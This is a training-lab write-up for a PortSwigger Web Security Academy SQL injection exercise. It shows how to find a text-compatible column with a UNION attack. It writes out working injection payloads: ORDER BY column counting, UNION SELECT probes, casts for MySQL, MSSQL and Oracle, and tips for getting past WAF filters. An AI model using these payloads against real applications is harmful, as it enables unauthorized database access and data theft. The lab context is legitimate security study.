---
title: "UNION Attack to Find a Text-Compatible Column | PortSwigger"
description: >-
  UNION Attack to Find a Text-Compatible Column notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: database
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# UNION Attack to Find a Text-Compatible Column

### SQL Injection UNION Attack, Finding a Column Containing Text

{% embed URL="https://portswigger.net/web-security/SQL-injection/union-attacks/lab-find-column-containing-text" %}

**Objective:** insert a `UNION` line containing the  test value (`PjNkGQ`) to identify which column accepts strings, then extract text data.

#### (1) Confirm the Number of Columns (if Not Already Known)

* Test with `ORDER BY` incremental:

    ```sql
    ' ORDER BY 1-- -
    ' ORDER BY 2-- -
    ' ORDER BY 3-- -
    ```

When `ORDER BY N` causes an error, the number of columns is `< N`.

#### 2) Inject a `UNION` Row Containing the Given Value

* Example for **3 columns**:

    ```sql
    ' UNION SELECT NULL, 'PjNkGQ', NULL-- -
    ```

— if the answer shows `PjNkGQ`, the **2nd column** is text compatible.

#### 3) Variants to Locate Visible Column

* Test the constant in each position:

    ```sql
    ' UNION SELECT 'PjNkGQ', NULL, NULL-- -
    ' UNION SELECT NULL, NULL, 'PjNkGQ'-- -
    ```
* Use separate constants to map visible columns:

    ```sql
    ' UNION SELECT 'A','B','C'-- -
    ```

#### (4) Manage Type Errors

* If `UNION` fails for type incompatibility, use `NULL` for non-text columns or cast the constant according to the GBD:
* **MySQL / PostgreSQL**:

      ```sql
      ' UNION SELECT NULL, CAST('PjNkGQ' AS CHAR), NULL-- -
      ```
  *   **MSSQL** :

      ```sql
      ' UNION SELECT NULL, CAST('PjNkGQ' AS VARCHAR(8000)), NULL-- -
      ```
  *   **Oracle** :

      ```sql
      ' UNION SELECT NULL, TO_CHAR('PjNkGQ'), NULL-- -
      ```
* If some columns require numerical types, leave `NULL` for them and place the text only in the candidate column.

#### 5) If a WAF / Filter Blocks `UNION`

* Vary comment / spacing: `-- -`, `--`, `/*... */`.
* Build the chain via functions (e.g. `CONCAT('P','jNkGQ')`) to bypass strict normalization.

#### (6) Expected Result

* The answer contains `PjNkGQ` → text column identified. From there build `UNION SELECT` for enumeration (tables/columns/dumps).
